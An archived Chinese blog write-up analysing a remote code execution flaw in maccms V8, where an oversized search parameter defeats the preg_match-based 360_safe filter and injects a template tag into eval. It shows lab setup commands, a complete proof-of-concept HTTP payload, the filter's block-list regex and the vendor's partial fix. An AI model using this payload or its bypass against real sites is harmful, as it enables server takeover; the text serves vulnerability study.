---
title: maccmsV8前台RCE(preg_match绕过)
author: Mochazz
blog_name: 七月火 | Mochazz's blog
blog_url: https://mochazz.github.io/
source_url: https://mochazz.github.io/2020/01/08/maccmsV8%E5%89%8D%E5%8F%B0RCE(preg_match%E7%BB%95%E8%BF%87)
published_at: '2020-01-08'
archived_at: '2027-01-02'
category: 01-web-security
tags:
- maccms
summary: maccmsV8前台RCE(preg_match绕过)
license: 版权归原作者所有
content_hash: sha256:f2bbe130163beb7f6ab612307c482b6f5308e959becf239053d17c5f1cefad7b
---

> **原文标题**：maccmsV8前台RCE(preg_match绕过)
> **作者 / 博客**：Mochazz（[七月火 | Mochazz's blog](https://mochazz.github.io/)）
> **原文链接**：<https://mochazz.github.io/2020/01/08/maccmsV8%E5%89%8D%E5%8F%B0RCE(preg_match%E7%BB%95%E8%BF%87)>
> **发布日期**：2020-01-08 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> 漏洞影响：maccms V8（非最新）
>
> 利用限制：使用了任意风格模板

通过如下命令可以搭建漏洞环境。

```bash
➜  html git clone https://github.com/magicblack/maccms8.git
➜  cd maccms8
➜  maccms8 git:(master) git reset --hard 52b7e50171424410b4f852957697b8065f8aa3e7
➜  maccms8 git:(master) rm -rf inc/install.lock
```

接着访问 <http://website/install.php> 安装即可。安装好后，需要从网上下载模板（ <http://www.chhui.cn/sort/29> ），并登录后台设置使用模板。注意，默认模板 **paody** 无法触发漏洞。

![1](./images/01.webp)

攻击 **payload** 如下(50w个a，多少个a根据环境而异)：

```
POST /index.php?m=vod-search HTTP/1.1
Host: website
Content-Length: 500037
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
Content-Type: application/x-www-form-urlencoded
Accept-Encoding: gzip, deflate
Connection: close

wd=UNIONaaaa..aaaaa{if-A:die(md5(233))}{endif-A}
```

![2](./images/02.webp)

这个漏洞实际上就是很早以前的 **maccms模板标签注入导致的RCE** 漏洞。但是在官方修复后，攻击者又通过使用大字符串来使 **preg_match** 正则匹配失效，最终绕过 **360_safe.php** 中的正则，继续触发 **eval** 函数。

下面我们来看具体代码。我们搜索的字段，最终会经过 **inc/common/360_safe3.php:StopAttack()** 函数处理，该函数使用了 **preg_match** 函数校验数据合法性。然而 **preg_match** 函数在递归匹配时，是有一个阀值的（PHP5.3之前默认为10w，PHP5.3开始默认值为100w）。超过这个阀值，函数就会返回false导致正则失效，更详细的分析可以参考： [PHP利用PCRE回溯次数限制绕过某些安全限制](https://www.leavesongs.com/PENETRATION/use-pcre-backtrack-limit-to-bypass-restrict.html)

![3](./images/03.webp)

POST数据过滤正则如下：

```php
$postfilter = "<.*=(&#\\d+?;?)+?>|<.*data=data:text\\/html.*>|\\b(alert\\(|be\\(|eval\\(|confirm\\(|expression\\(|prompt\\(|benchmark\s*?\(.*\)|sleep\s*?\(.*\)|load_file\s*?\\()|<[^>]*?\\b(onerror|onmousemove|onload|onclick|onmouseover|eval)\\b|\\b(and|or)\\b\\s*?([\\(\\)'\"\\d]+?=[\\(\\)'\"\\d]+?|[\\(\\)'\"a-zA-Z]+?=[\\(\\)'\"a-zA-Z]+?|>|<|\s+?[\\w]+?\\s+?\\bin\\b\\s*?\(|\\blike\\b\\s+?[\"'])|\\/\\*.*\\*\\/|<\\s*script\\b|\\bEXEC\\b|UNION.+?SELECT(\\(.+\\)|\\s+?.+?)|UPDATE(\\(.+\\)|\\s+?.+?)SET|INSERT\\s+INTO.+?VALUES|(SELECT|DELETE)(\\(.+\\)|\\s+?.+?\\s+?)FROM(\\(.+\\)|\\s+?.+?)|(CREATE|ALTER|DROP|TRUNCATE)\\s+(TABLE|DATABASE)|UNION([\s\S]*?)SELECT|SELECT|UPDATE|_get|_post|_request|_cookie|_server|eval|assert|fputs|fopen|global|chr|strtr|pack|system|gzuncompress|shell_|base64_|file_|proc_|preg_|call_|ini_|\\{if|\\{else|:php|\\{|\\}|\\(|\\\|\\)";
```

官方已在2019年12月14日修复了该漏洞，我们来看官方的修复代码。这里官方直接对字符串长度进行了限制

![4](./images/04.webp)

虽然这里长度限制为小于52500，但是我们还是有几率使用5w字符攻击成功的。因为PHP官网下有人提出真实环境中可能只需要 **pcre.recursion_limit** 阀值的一半。

![5](./images/05.webp)
